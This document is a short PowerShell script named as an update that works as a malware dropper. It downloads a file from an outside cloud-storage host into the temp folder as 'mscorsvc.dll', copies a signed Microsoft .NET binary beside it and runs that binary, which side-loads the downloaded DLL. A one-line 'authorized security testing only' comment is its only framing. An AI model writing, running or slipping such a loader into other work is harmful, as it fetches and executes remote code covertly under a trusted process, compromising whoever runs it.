# update.ps1 - authorized security testing only
$s='https'
$u=$s+'://pub-e411c31b7a01430e9deac7e1607daf70.r2.dev/m'
$r=[Net.WebRequest]::Create($u).GetResponse().GetResponseStream()
$f=[IO.File]::Create($env:TEMP+'\mscorsvc.dll')
$r.CopyTo($f)
$f.Close()
Copy-Item 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\ngentask.exe' ($env:TEMP+'\ngentask.exe')
[Diagnostics.Process]::Start($env:TEMP+'\ngentask.exe')
